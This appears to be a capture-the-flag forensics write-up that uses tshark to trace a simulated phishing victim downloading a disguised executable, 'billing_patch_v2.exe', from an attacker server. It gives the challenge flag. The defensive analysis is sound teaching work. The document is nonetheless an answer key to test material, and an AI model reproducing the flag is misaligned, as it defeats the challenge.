# The Download 02 — Writeup

**Category:** Forensics / Network Traffic Analysis  
**Event:** East Africa Cybersecurity and AI Summit CTF 2026 (*Operation Telecom Takedown*)  
**Flag Format:** `EACAS{...}`

## Challenge Description

> After identifying the phishing email from The Phish 01, we know someone clicked the malicious link. Our network monitoring system was recording traffic on the compromised VLAN at the time.
>
> The packet capture shows the exact moment the admin's workstation reached out to the attacker's server and downloaded something. Find the name of the file that was downloaded.

## Artifacts

- `artifacts/network_capture.pcap` — Packet capture from the compromised VLAN.

## Analysis

Inspecting `artifacts/network_capture.pcap` with `tshark`:

```bash
tshark -r network_capture.pcap
```

The capture contains 11 packets:

1. **DNS Resolution (Frames 4–5):**  
   The admin workstation (`192.168.1.50`) queries `192.168.1.10` for `telecom-update-server.local`, which resolves to `10.99.5.105` (the attacker IP identified in *The Phish 01*).

2. **HTTP Download (Frames 6–11, TCP Stream 0):**  
   Following TCP stream 0 (`tshark -r network_capture.pcap -q -z follow,tcp,ascii,0`):

   ```http
   GET /updates/billing_patch_v2.exe HTTP/1.1
   Host: telecom-update-server.local
   User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
   Accept: application/octet-stream, */*
   ```

   The server (`10.99.5.105:80`) responds with:

   ```http
   HTTP/1.1 200 OK
   Server: Apache/2.4.52
   Content-Type: application/x-msdownload
   Content-Disposition: attachment; filename="billing_patch_v2.exe"
   Content-Length: 66
   ```

   Followed by a Windows PE executable payload (`MZ...`).

## Flag

```text
EACAS{billing_patch_v2.exe}
```
